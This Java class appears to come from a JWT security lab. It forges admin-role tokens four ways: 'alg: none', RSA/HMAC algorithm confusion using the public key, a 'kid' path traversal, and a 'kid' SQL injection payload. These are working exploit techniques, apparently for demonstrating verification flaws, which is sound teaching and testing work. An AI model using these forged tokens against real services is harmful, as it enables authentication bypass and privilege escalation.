// Forged tokens built only from public information. Author: Animesh Kumar Dubey
package dev.animesh.secobs.jwt.pitfalls;

import java.nio.charset.StandardCharsets;
import java.util.Base64;
import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;

final class Attacks {
    static final String ADMIN = "{\"iss\":\"https://issuer.lab.test\",\"aud\":\"orders-api\",\"sub\":\"attacker\",\"role\":\"admin\"}";

    private Attacks() {}

    static String seg(String json) {
        return Base64.getUrlEncoder().withoutPadding().encodeToString(json.getBytes(StandardCharsets.UTF_8));
    }

    static String hs256(String headerJson, String claimsJson, byte[] secret) throws Exception {
        String input = seg(headerJson) + "." + seg(claimsJson);
        Mac mac = Mac.getInstance("HmacSHA256");
        mac.init(new SecretKeySpec(secret, "HmacSHA256"));
        return input + "." + Base64.getUrlEncoder().withoutPadding().encodeToString(mac.doFinal(input.getBytes(StandardCharsets.US_ASCII)));
    }

    static String algNone() {
        return seg("{\"alg\":\"none\",\"typ\":\"JWT\"}") + "." + seg(ADMIN) + ".";
    }

    static String algConfusion(String publicPem) throws Exception {
        return hs256("{\"alg\":\"HS256\",\"kid\":\"rsa-1\"}", ADMIN, publicPem.getBytes(StandardCharsets.US_ASCII));
    }

    static String kidTraversal(byte[] robots) throws Exception {
        return hs256("{\"alg\":\"HS256\",\"kid\":\"../public/robots.txt\"}", ADMIN, robots);
    }

    static String kidSql() throws Exception {
        return hs256("{\"alg\":\"HS256\",\"kid\":\"nope' UNION SELECT 'attacker-key\"}", ADMIN,
                "attacker-key".getBytes(StandardCharsets.US_ASCII));
    }
}
